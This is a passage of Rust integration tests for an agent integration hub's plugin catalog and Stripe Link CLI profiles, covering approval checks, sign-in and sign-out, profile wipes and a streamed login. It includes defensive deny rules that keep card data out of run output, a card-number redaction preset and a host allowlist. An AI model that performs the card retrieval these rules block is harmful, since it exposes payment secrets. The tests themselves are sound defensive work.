    let mut w = World::open_with("integrations-own-plugins-reserved", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE], Runs::Laptop, before).await;
    let studio = w.studio_id.clone();
    let plugins = |w: &World| w.hub.client().get("read", json!({ "name": "integration.catalog", "args": {} }))["plugins"].clone();
    let row = |listed: &Value, id: &str| listed.as_array().unwrap().iter().find(|row| row["id"] == id).cloned().unwrap_or_else(|| panic!("{id} is not listed: {listed}"));

    let listed = plugins(&w);
    for (id, why) in [(WEATHERDESK, "extra_params response_mode is reserved for the sign-in itself"), (QUERIED, "auth.oauth.authorize_url has a query or a fragment")] {
        let row = row(&listed, id);
        assert_eq!(row["state"], "error", "{row}");
        assert!(row["error"].as_str().is_some_and(|said| said.contains(why)), "{row}");
        assert!(refusal(w.client.cmd("integration.plugin_approve", json!({ "plugin": id })).unwrap_err()).contains("no longer passes its checks"));
        w.refused(EXEC_TOOL, json!({ "integration": id, "args": ["deploys", "list"] })).await;
    }
    let call = w.call("integration_catalog", json!({ "query": "weatherdesk" })).await;
    assert!(!w.result(&call).await.content.contains(WEATHERDESK), "no agent finds it");

    // Removed, its connection with it, and what that ran with no profile
    // wiped off its machine. The other was never connected: nothing to wipe.
    w.client.done("integration.plugin_remove", json!({ "plugin": WEATHERDESK }));
    let wipe = w.studio_answers(IntegrationResult::ProfileWiped { removed_secrets: false, removed_profile_dir: false, left: None }).await;
    assert_eq!(wipe.op, IntegrationOp::ProfileWipe { integration_id: WEATHERDESK.into(), profile: "default".into() });
    w.client.done("integration.plugin_remove", json!({ "plugin": QUERIED }));
    assert_eq!(plugins(&w), json!([]));
    assert!(!w.client.get("rows", json!({ "kind": "integration_connection" })).to_string().contains(WEATHERDESK));

    // Added again with its file put right.
    let mut client = w.hub.client();
    let file = json!({ "file": PLUGIN_FILE, "node": studio });
    let asked = tokio::task::spawn_blocking(move || client.cmd("integration.plugin_add", file));
    w.studio_answers(read_as(&signs_in(WEATHERDESK, at, json!({ "prompt": "consent" })))).await;
    asked.await.unwrap().unwrap();
    w.client.done("integration.plugin_approve", json!({ "plugin": WEATHERDESK }));
    let row = row(&plugins(&w), WEATHERDESK);
    assert_eq!((row["state"].as_str(), &row["execution"]["sign_ins"][0]["extra_params"]), (Some("ok"), &json!({ "prompt": "consent" })), "{row}");
}

/// `itm_01M9WFBJET4S81Z8PMY4NYWDV1` (spec `waves/active` #17560): Stripe
/// Link through the hub. A machine from before the third runtime wave is
/// sent nothing of it; on one that runs it, a read-only grant retrieves a
/// spend request's status and never its card (refused here, and the node
/// sent the flag to hold too), standard may pass `--include`; every run
/// carries the output redaction and the session file; the owner's check
/// passes only on `authenticated: true`; the owner signs the profile out
/// (kept as "Signed out"); and removing it wipes its folder, session and
/// all, off the machine.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn stripe_link_is_checked_by_its_json_held_to_its_levels_signed_out_and_wiped() {
    // A studio from before: nothing of Stripe Link's goes to it.
    let mut old = World::open("integrations-proxy-link-old", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = old.studio_id.clone();
    old.client.done("integration.connect", json!({ "integration_id": "stripe-link", "default_node": studio }));
    let signed = old.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Work", "slug": "work", "provider": "payments", "capability_tier": "admin" }));
    old.hub.signed_in(&signed);
    old.grant("stripe-link", "standard");
    let refused = old.refused(EXEC_TOOL, json!({ "integration": "stripe-link", "profile": "work", "args": ["payment-methods", "list", "--format", "json"] })).await;
    assert!(refused.contains("update this machine's pill.dev"), "{refused}");
    for step in ["probe", "logout"] {
        let mut client = old.hub.client();
        let refused = tokio::task::spawn_blocking(move || client.cmd("integration.owner_step", json!({ "integration_id": "stripe-link", "profile_id": "work", "step": step }))).await.unwrap().unwrap_err();
        assert!(refused.to_string().contains("update this machine's pill.dev"), "{step}: {refused}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(500), old.studio.until("an order", order_of)).await.is_err(), "nothing was sent to the older machine");
    drop(old);

    let mut w = World::open("integrations-proxy-link", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    w.client.done("integration.connect", json!({ "integration_id": "stripe-link", "default_node": studio }));

    // Before any profile is kept (`#17225` N1): the owner's sign-in and
    // sign-out under the way in named still read and write the profile's own
    // session file.
    for (step, word) in [("login", "login"), ("logout", "logout")] {
        let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "step": step, "provider": "payments" }));
        let order = w.studio_runs("{}\n").await;
        let IntegrationOp::OwnerStep { run, .. } = &order.op else { panic!("{:?}", order.op) };
        assert_eq!((run.argv[..2].to_vec(), run.profile.as_str()), (words(&["auth", word]), "default"), "{step}");
        assert_eq!(run.profile_files.get("LINK_AUTH_FILE").map(String::as_str), Some("link-cli/session.json"), "{step}");
        assert!(run.output_redaction.is_some(), "{step}");
        assert!(asked.await.unwrap().is_ok(), "{step}");
    }

    let work = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Work", "slug": "work", "provider": "payments", "capability_tier": "admin" }));

    w.hub.signed_in(&work);

    // Read-only: a spend request's status, never its card.
    w.grant("stripe-link", "read_only");
    for args in [json!(["spend-request", "retrieve", "lsrq_1", "--include", "card"]), json!(["spend-request", "retrieve", "lsrq_1", "--include=card", "--format", "json"])] {
        let refused = w.refused(EXEC_TOOL, json!({ "integration": "stripe-link", "args": args })).await;
        assert!(refused.contains("--include"), "{refused}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(500), w.studio.until("an order", order_of)).await.is_err(), "refused before the studio is asked");
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "args": ["spend-request", "retrieve", "lsrq_1", "--format", "json"] })).await;
    let order = w.studio_runs("{\"id\":\"lsrq_1\",\"status\":\"pending_approval\"}\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(run.blocked_flags.iter().any(|rule| rule.flag == "--include"), "the node holds a read-only call to it too: {:?}", run.blocked_flags);
    assert_eq!(run.output_redaction.as_ref().map(|rule| rule.presets.clone()), Some(vec![RedactionPreset::PaymentCard]), "every run is scrubbed of card numbers");
    assert_eq!(run.profile_files.get("LINK_AUTH_FILE").map(String::as_str), Some("link-cli/session.json"));
    assert!(run.profile_dirs.is_empty() && run.proxied, "{run:?}");
    assert_eq!(run.allowed_hosts, words(&["api.link.com", "login.link.com", "app.link.com"]), "a call from elsewhere reaches only Link's own hosts");
    // Printed by its status alone, so the hub looks for itself, held to the
    // same level. It is told nothing here, and so follows nothing.
    let order = tokio::time::timeout(QUICK, link_says(&mut w, &Value::Null)).await.expect("the hub looks");
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.argv, words(&["spend-request", "retrieve", "lsrq_1", "--format", "json"]));
    assert!(run.blocked_flags.iter().any(|rule| rule.flag == "--include") && run.output_redaction.is_some(), "{run:?}");
    let result = w.result(&call).await;
    assert!(result.error.is_none(), "{result:?}");

    // Standard: the card, into a file of the caller's own, never into the
    // run's output (and so the transcript): `--include card` alone is
    // refused before the studio is asked.
    w.grant("stripe-link", "standard");
    for args in [json!(["spend-request", "retrieve", "lsrq_1", "--include", "card", "--format", "json"]), json!(["spend-request", "retrieve", "lsrq_1", "--include=card"])] {
        let refused = w.refused(EXEC_TOOL, json!({ "integration": "stripe-link", "args": args })).await;
        assert!(refused.contains("--output-file") && refused.contains("mktemp -d"), "{refused}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(500), w.studio.until("an order", order_of)).await.is_err(), "refused before the studio is asked");
    let call = w.call(EXEC_TOOL, json!({ "integration": "stripe-link", "args": ["spend-request", "retrieve", "lsrq_1", "--include", "card", "--output-file", "card.json", "--format", "json"] })).await;
    let order = w.studio_runs("{\"card\":{\"brand\":\"visa\",\"last4\":\"4242\",\"number\":\"[redacted]\"}}\n").await;
    let IntegrationOp::Exec { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert!(!run.blocked_flags.iter().any(|rule| rule.flag == "--include"), "{:?}", run.blocked_flags);
    assert!(run.blocked_flags.iter().any(|rule| rule.flag == "--approve"), "every level's flags still hold");
    assert!(w.result(&call).await.error.is_none());

    // The owner's check: the test, and what its JSON must say.
    let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "profile_id": "work", "step": "probe" }));
    let order = w.studio_answers(IntegrationResult::Probed { found: true, ok: true, reason: None }).await;
    let IntegrationOp::Probe { run, expect_json, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.argv, words(&["auth", "status", "--format", "json"]));
    assert_eq!(expect_json.get("0.authenticated"), Some(&json!(true)), "link-cli prints a list of one status");
    assert!(run.output_redaction.is_some() && run.profile_files.contains_key("LINK_AUTH_FILE"));
    assert!(asked.await.unwrap().is_ok());
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": work }))["row"].clone();
    assert_eq!(row["auth_state"], "ok", "{row}");

    // Signed out: under its own way in alone; then kept as signed out.
    let refused = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "profile_id": "work", "step": "logout", "provider": "insights" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not `insights`"), "{refused}");
    // Signed in again likewise (Step 3 audit `#45070` m1): a profile named
    // signs in under its own way in alone, never one named beside it.
    let refused = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "profile_id": "work", "step": "login", "provider": "insights" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not `insights`") && refused.to_string().contains("signed in under the profile's own way in"), "{refused}");
    let refused = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "profile_id": "work", "step": "logoff" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("`logout`"), "{refused}");
    let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "profile_id": "work", "step": "logout", "provider": "payments" }));
    let order = w.studio_runs("{\"logged_out\":true}\n").await;
    let IntegrationOp::OwnerStep { run, step, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!((*step, run.argv.clone(), run.profile.as_str()), (OwnerStep::Logout, words(&["auth", "logout", "--format", "json"]), "work"));
    assert!(run.profile_files.contains_key("LINK_AUTH_FILE"), "it signs out of the profile's own session file");
    let done = asked.await.unwrap().unwrap();
    assert_eq!((done["output"]["kind"].as_str(), done["output"]["ok"].as_bool()), (Some("integration_owner_step"), Some(true)), "{done}");
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": work }))["row"].clone();
    assert_eq!((row["auth_state"].as_str(), row["auth_reason"].as_str()), (Some("expired"), Some("Signed out")), "{row}");
    // A sign-out that did not finish leaves the profile as it was.
    let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "profile_id": "work", "step": "probe" }));
    w.studio_answers(IntegrationResult::Probed { found: true, ok: true, reason: None }).await;
    assert!(asked.await.unwrap().is_ok());
    let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "profile_id": "work", "step": "logout" }));
    let failed = IntegrationRunOutput { exit_code: Some(1), stdout: String::new(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: "network down".into(), truncated: false, duration_ms: 3, live_view_url: None };
    w.studio_answers(IntegrationResult::Ran(failed)).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"].as_bool(), Some(false));
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": work }))["row"].clone();
    assert_eq!(row["auth_state"], "ok", "{row}");

    // A sign-out naming no profile, with a profile kept under the `default`
    // slug (Review 1 Minor 1): that profile's, under its own way in, and
    // kept as signed out.
    let default = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Default", "slug": "default", "provider": "payments", "capability_tier": "admin" }));
    w.hub.signed_in(&default);
    let refused = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "step": "logout", "provider": "insights" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not `insights`"), "{refused}");
    let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "step": "logout" }));
    let order = w.studio_runs("{\"authenticated\":false}\n").await;
    let IntegrationOp::OwnerStep { run, step, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!((*step, run.profile.as_str()), (OwnerStep::Logout, "default"));
    assert!(asked.await.unwrap().is_ok());
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": default }))["row"].clone();
    assert_eq!((row["auth_state"].as_str(), row["auth_reason"].as_str()), (Some("expired"), Some("Signed out")), "{row}");
    w.client.done("integration.profile_remove", json!({ "profile": default }));
    let order = tokio::time::timeout(QUICK, w.studio.until("the default profile's wipe", order_of)).await.expect("the wipe is sent");
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::ProfileWiped { removed_secrets: false, removed_profile_dir: true, left: None } })).await;

    // Removed: its folder, the session file in it, goes off the studio.
    w.client.done("integration.profile_remove", json!({ "profile": work }));
    let order = tokio::time::timeout(QUICK, w.studio.until("the wipe", order_of)).await.expect("the wipe is sent");
    assert_eq!(order.op, IntegrationOp::ProfileWipe { integration_id: "stripe-link".into(), profile: "work".into() });
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::ProfileWiped { removed_secrets: false, removed_profile_dir: true, left: None } })).await;
}

/// `itm_01M9YVX12JC1JJW4ZJKC4MR3KR` (spec `waves/active` #18395, fix 3):
/// the owner's sign-in and check naming no profile run in the `default`
/// folder, as the sign-out does. With no profile kept there yet they run
/// under the way in named, no row to keep; once one is kept under that
/// slug they are that profile's: held to its own way in, on its own
/// machine, and its check kept on its row. Where another machine is named
/// they are a setup of its own there, that profile's row untouched.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_sign_in_or_check_naming_no_profile_is_the_kept_default_profiles() {
    let mut w = World::open("integrations-proxy-link-default", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE], Runs::LaptopHosts).await;
    let (studio, laptop) = (w.studio_id.clone(), w.laptop_id.clone());
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    w.client.done("integration.connect", json!({ "integration_id": "stripe-link", "default_node": studio }));
    let work = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Work", "slug": "work", "provider": "insights", "capability_tier": "admin" }));

    // No `default` profile kept: the way in named, whichever it is, and no
    // row to hold it to (another profile is never taken for it).
    for (provider, own_flag) in [("payments", "--no-financial-insights"), ("insights", "--no-agentic-payments")] {
        let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "step": "login", "provider": provider }));
        let order = w.studio_runs("{}\n").await;
        let IntegrationOp::OwnerStep { run, step, .. } = &order.op else { panic!("{:?}", order.op) };
        assert_eq!((*step, run.argv[..2].to_vec(), run.profile.as_str()), (OwnerStep::Login, words(&["auth", "login"]), "default"), "{provider}");
        assert!(run.argv.iter().any(|arg| arg == own_flag), "the way named signs in: {provider} {:?}", run.argv);
        assert!(asked.await.unwrap().is_ok(), "{provider}");

        let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "step": "probe", "provider": provider }));
        let order = w.studio_answers(IntegrationResult::Probed { found: true, ok: false, reason: Some("not signed in".into()) }).await;
        let IntegrationOp::Probe { run, .. } = &order.op else { panic!("{:?}", order.op) };
        assert_eq!((run.argv.clone(), run.profile.as_str()), (words(&["auth", "status", "--format", "json"]), "default"), "{provider}");
        assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"].as_bool(), Some(false), "{provider}");
    }
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": work }))["row"].clone();
    assert!(row.get("last_tested_at").is_none_or(Value::is_null) && row["auth_state"] != "expired", "another profile's row is never kept for the default folder's check: {row}");

    // A `default` profile kept: held to its own way in.
    let default = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Default", "slug": "default", "provider": "payments", "capability_tier": "admin" }));
    let refused = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "step": "login", "provider": "insights" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not `insights`") && refused.to_string().contains("signed in under the profile's own way in"), "{refused}");
    let refused = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "step": "probe", "provider": "insights" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not `insights`") && refused.to_string().contains("a check runs under the profile's own way in"), "{refused}");
    assert!(tokio::time::timeout(Duration::from_millis(500), w.studio.until("an order", order_of)).await.is_err(), "nothing refused was sent");

    // Another machine named: a setup of its own there, under the way in
    // named, never the kept profile's.
    let ran = IntegrationRunOutput { exit_code: Some(0), stdout: "{}\n".into(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: String::new(), truncated: false, duration_ms: 3, live_view_url: None };
    for (step, result) in [("login", IntegrationResult::Ran(ran)), ("probe", IntegrationResult::Probed { found: true, ok: false, reason: Some("not signed in".into()) })] {
        let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "step": step, "provider": "insights", "node_id": laptop }));
        let order = tokio::time::timeout(QUICK, w.laptop.until("the laptop's order", order_of)).await.expect("the laptop is asked");
        let (IntegrationOp::OwnerStep { run, .. } | IntegrationOp::Probe { run, .. }) = &order.op else { panic!("{:?}", order.op) };
        assert_eq!(run.profile, "default", "{step}");
        w.laptop.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result })).await;
        assert!(asked.await.unwrap().is_ok(), "{step}");
    }
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": default }))["row"].clone();
    assert!(row.get("last_tested_at").is_none_or(Value::is_null) && row["auth_state"] != "expired", "another machine's check is never kept on the profile's row: {row}");

    // Signed in under its own way in, named or not.
    for args in [json!({ "integration_id": "stripe-link", "step": "login" }), json!({ "integration_id": "stripe-link", "step": "login", "provider": "payments", "node_id": studio })] {
        let asked = cmd(&w, "integration.owner_step", args.clone());
        let order = w.studio_runs("{}\n").await;
        let IntegrationOp::OwnerStep { run, step, .. } = &order.op else { panic!("{:?}", order.op) };
        assert_eq!((*step, run.argv[..2].to_vec(), run.profile.as_str()), (OwnerStep::Login, words(&["auth", "login"]), "default"), "{args}");
        assert!(run.argv.iter().any(|arg| arg == "--no-financial-insights"), "the profile's own way in signs in: {:?}", run.argv);
        assert_eq!(run.profile_files.get("LINK_AUTH_FILE").map(String::as_str), Some("link-cli/session.json"), "{args}");
        assert!(asked.await.unwrap().is_ok(), "{args}");
    }

    // Its check kept on its row: not passing, then passing.
    let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "step": "probe" }));
    let order = w.studio_answers(IntegrationResult::Probed { found: true, ok: false, reason: Some("not signed in".into()) }).await;
    let IntegrationOp::Probe { run, expect_json, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.profile, "default");
    assert_eq!(expect_json.get("0.authenticated"), Some(&json!(true)), "the `payments` way's own check");
    assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"].as_bool(), Some(false));
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": default }))["row"].clone();
    assert_eq!(row["auth_state"], "expired", "{row}");
    let asked = cmd(&w, "integration.owner_step", json!({ "integration_id": "stripe-link", "step": "probe", "provider": "payments" }));
    w.studio_answers(IntegrationResult::Probed { found: true, ok: true, reason: None }).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"].as_bool(), Some(true));
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": default }))["row"].clone();
    assert_eq!(row["auth_state"], "ok", "{row}");
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": work }))["row"].clone();
    assert!(row.get("last_tested_at").is_none_or(Value::is_null), "{row}");
}

/// `itm_01M9YVX12JC1JJW4ZJKC4MR3KR` (Step 3 audit `#45070`, P2-1): a live
/// sign-in naming no profile runs in the `default` folder as
/// `integration.owner_step`'s does, so with a profile kept under that slug
/// it is that profile's: held to its own way in, on its own machine, and
/// started under that way in (here `insights`, not the manifest's first),
/// nothing sent for what is refused.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_live_sign_in_naming_no_profile_is_the_kept_default_profiles() {
    let mut w = World::open(
        "integrations-proxy-link-default-live",
        &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE, INTEGRATION_OWNER_STEP_STREAM_FEATURE],
        Runs::Laptop,
    )
    .await;
    let studio = w.studio_id.clone();
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    w.client.done("integration.connect", json!({ "integration_id": "stripe-link", "default_node": studio }));
    w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Default", "slug": "default", "provider": "insights", "capability_tier": "admin" }));

    // Its own way in: another named is refused.
    let refused = cmd(&w, "integration.owner_step_start", json!({ "integration_id": "stripe-link", "step": "login", "provider": "payments" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("not `payments`") && refused.to_string().contains("signs in again under the profile's own way in"), "{refused}");
    assert!(tokio::time::timeout(Duration::from_millis(500), w.studio.until("an order", order_of)).await.is_err(), "nothing refused was sent");

    // Started under its own way in, named or not.
    for args in [json!({ "integration_id": "stripe-link" }), json!({ "integration_id": "stripe-link", "step": "login", "provider": "insights", "node_id": studio })] {
        let asked = cmd(&w, "integration.owner_step_start", args.clone());
        let order = tokio::time::timeout(QUICK, w.studio.until("the start", order_of)).await.expect("the studio is asked");
        let IntegrationOp::OwnerStepStart { session_id, run, step, .. } = &order.op else { panic!("{:?}", order.op) };
        assert_eq!((*step, run.argv[..2].to_vec(), run.profile.as_str()), (OwnerStep::Login, words(&["auth", "login"]), "default"), "{args}");
        assert!(run.argv.iter().any(|arg| arg == "--no-agentic-payments") && !run.argv.iter().any(|arg| arg == "--no-financial-insights"), "the profile's own way in signs in: {args} {:?}", run.argv);
        assert_eq!(run.profile_files.get("LINK_AUTH_FILE").map(String::as_str), Some("link-cli/session.json"), "{args}");
        let session = session_id.clone();
        w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::OwnerStepStarted { session_id: session.clone() } })).await;
        assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_owner_step_started", "session_id": session }), "{args}");
    }
}

/// Review 2 m3: the hub's plugins file lost as a whole leaves the approved
/// plugin's custom connection behind: listed to the owner as an error, and
/// removed with its access by the plugin's id.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_connection_left_by_a_lost_plugins_file_is_listed_and_removed() {
    let mut w = World::open("integrations-own-plugins-orphan", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_CUSTOM_PLUGINS_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let catalog = |w: &World| {
        let mut client = w.hub.client();
        client.get("read", json!({ "name": "integration.catalog", "args": {} }))
    };
    let mut client = w.hub.client();
    let asked = tokio::task::spawn_blocking(move || client.cmd("integration.plugin_add", json!({ "file": PLUGIN_FILE, "node": studio })));
    w.studio_answers(read_as(&own_plugin(WEATHERDESK))).await;
    asked.await.unwrap().unwrap();
    w.client.done("integration.plugin_approve", json!({ "plugin": WEATHERDESK }));
    w.grant(WEATHERDESK, "standard");
    // A built-in's connection, even one the record keeps at the custom
    // tier (`orphaned`'s built-in check, not its tier's, keeps it out), and
    // an unknown id's of another tier: never listed as plugins, never
    // removed as one.
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "github", "tier": "custom", "default_node": studio }));
    w.client.done("integration.connect", json!({ "integration_id": "com.example.other", "default_node": studio }));
    w.hub.stop();
    std::fs::write(w.hub.data.join("integrations").join("custom_plugins.json"), "{not json").unwrap();
    w.hub.start_again();
    let listed = catalog(&w);
    let row = listed["plugins"].as_array().unwrap().iter().find(|r| r["id"] == WEATHERDESK).cloned().unwrap_or_else(|| panic!("listed: {listed}"));
    assert_eq!((row["state"].as_str(), row["node"].as_str()), (Some("error"), Some(w.studio_id.as_str())), "{row}");
    assert!(row["error"].as_str().is_some_and(|why| why.contains("no plugin of this id is kept")), "{row}");
    assert_eq!(listed["plugins"].as_array().unwrap().len(), 1, "only the custom connection: {listed}");
    assert!(refusal(w.client.cmd("integration.plugin_approve", json!({ "plugin": WEATHERDESK })).unwrap_err()).contains("no plugin"));

    let removed = w.client.done("integration.plugin_remove", json!({ "plugin": WEATHERDESK }));
    assert_eq!(removed["output"], json!({ "kind": "integration_plugin_removed", "id": WEATHERDESK }));
    assert_eq!(catalog(&w)["plugins"], json!([]));
    assert!(!w.client.get("rows", json!({ "kind": "integration_connection" })).to_string().contains(WEATHERDESK));
    assert!(!w.client.get("rows", json!({ "kind": "integration_access" })).to_string().contains(WEATHERDESK));
    // A connection of another tier, or a built-in's at any tier, is never
    // removed so.
    let kept = w.client.get("rows", json!({ "kind": "integration_connection" }));
    let github = kept.as_array().unwrap().iter().find(|r| r["row"]["integration_id"] == "github").map(|r| r["row"].clone()).unwrap_or_else(|| panic!("github stays connected: {kept}"));
    assert_eq!(github["tier"], "custom", "github's connection is kept at the custom tier: {github}");
    for id in ["github", "com.example.other"] {
        assert!(refusal(w.client.cmd("integration.plugin_remove", json!({ "plugin": id })).unwrap_err()).contains("no plugin"), "{id}");
        assert!(w.client.get("rows", json!({ "kind": "integration_connection" })).to_string().contains(id), "{id} stays connected");
    }
}

/// §15.3: a live sign-in session, through the real hub, with the studio
/// answering as a node with `integration_owner_step_stream` does. The
/// owner's `login` starts under an id the hub mints; each poll goes to the
/// machine that runs it and what it read is checked again on the way back
/// (its escapes stripped, an address that is not `https` dropped); a
/// session that ended is forgotten; a cancel reaches the machine; nothing
/// of any of it is written anywhere the hub keeps files.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_live_sign_in_streams_through_the_hub_and_nothing_of_it_is_kept() {
    let mut w = World::open(
        "integrations-proxy-owner-step-stream",
        &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE, INTEGRATION_OWNER_STEP_STREAM_FEATURE],
        Runs::Laptop,
    )
    .await;
    let studio = w.studio_id.clone();
    let cmd = |w: &World, name: &'static str, args: Value| {
        let mut client = w.hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    w.client.done("integration.connect", json!({ "integration_id": "github", "default_node": studio }));

    // Only `login` streams.
    let refused = cmd(&w, "integration.owner_step_start", json!({ "integration_id": "github", "step": "probe" })).await.unwrap().unwrap_err();
    assert!(refused.to_string().contains("`step: login` alone"), "{refused}");

    // Started: the manifest's own `login`, under the hub's id, for the
    // longest a session runs.
    let asked = cmd(&w, "integration.owner_step_start", json!({ "integration_id": "github", "step": "login" }));
    let order = tokio::time::timeout(QUICK, w.studio.until("the start", order_of)).await.expect("the studio is asked");
    let IntegrationOp::OwnerStepStart { session_id, run, step, timeout_ms, stdin_pipe: false } = &order.op else { panic!("{:?}", order.op) };
    assert!(session_id.starts_with("ostep_"), "{session_id}");
    assert_eq!((step, *timeout_ms), (&OwnerStep::Login, 900_000));
    assert_eq!(run.argv[..2], words(&["auth", "login"]));
    let session = session_id.clone();
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::OwnerStepStarted { session_id: session.clone() } })).await;
    let started = asked.await.unwrap().unwrap();
    assert_eq!(started["output"], json!({ "kind": "integration_owner_step_started", "session_id": session }));

    // A poll: what the studio read so far, checked again on the hub.
    let asked = cmd(&w, "integration.owner_step_poll", json!({ "session_id": session, "after_seq": 0, "wait_ms": 60_000 }));
    let order = tokio::time::timeout(QUICK, w.studio.until("the poll", order_of)).await.expect("the studio is asked");
    assert_eq!(order.op, IntegrationOp::OwnerStepPoll { session_id: session.clone(), after_seq: 0, wait_ms: 5_000 }, "a poll waits 5 seconds at most");
    let chunks = vec![OwnerStepChunk { seq: 1, stream: OwnerStepStream::Stdout, text: "! First copy your one-time code: \u{1b}[1mWXYZ-1234\u{1b}[0m\n".into() }];
    let parsed = OwnerStepParsed { device_code: Some("WXYZ-1234".into()), verification_uri: Some("http://github.com/login/device".into()), expires_in_secs: Some(900), ..OwnerStepParsed::default() };
